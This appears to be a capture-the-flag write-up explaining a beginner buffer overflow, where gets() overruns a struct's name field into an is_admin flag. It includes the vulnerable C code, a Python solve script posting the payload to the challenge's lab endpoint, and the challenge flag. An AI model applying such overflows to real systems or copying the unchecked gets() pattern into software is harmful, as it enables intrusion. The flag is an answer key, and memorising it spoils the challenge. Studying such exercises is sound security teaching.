# Overflowing Ooze

**Event:** L3m0n CTF 2026
**Category:** pwn
**Flag:** `L3m0n{99729af6855230fcd26e57976327d406}`

---

A 75-point introduction to adjacent-struct overflows. Source included,
short enough to read in one go:

```c
struct {
    char name[16];     /* your name tag */
    int  is_admin;     /* right after it in memory */
} badge;

badge.is_admin = 0;
gets(badge.name);      /* no length check */
...
if (badge.is_admin != 0) print_flag();
```

::: insight
`name` and `is_admin` sit next to each other in the struct with no
padding between them, so the 17th byte written into `name` spills
straight into the low byte of `is_admin`. `gets()` has no length limit
at all, so there's nothing stopping it.
:::

The lesson runs this through a stack visualizer at `/lab/pwn/ooze`,
whose Run button posts the raw input as JSON (with `\xNN` escapes
supported) and reports the simulated `is_admin` value:

```python
import json, urllib.request

body = json.dumps({"input": "A" * 16 + r"\x41"}).encode()
req = urllib.request.Request(
    "https://beginner.l3m0nctf.xyz/lab/pwn/ooze/run",
    data=body, headers={"Content-Type": "application/json"})
print(json.load(urllib.request.urlopen(req))["flag"])
```

```
L3m0n{99729af6855230fcd26e57976327d406}
```

::: pitfall
Two length mistakes bite if you rush:

- **Exactly 16 bytes doesn't work.** `gets()` always appends a trailing
  NUL, which lands right on `is_admin`'s first byte and zeroes it back
  out. You need 17 bytes so the NUL goes somewhere harmless, one byte
  past where `is_admin` starts.
- **Going too far is worse, not better.** From 25 bytes onward the
  overflow reaches the saved RBP and return address, and the simulator
  reports a segfault instead of a flag. There's a narrow window, not an
  "overflow more to be safe" margin.
:::
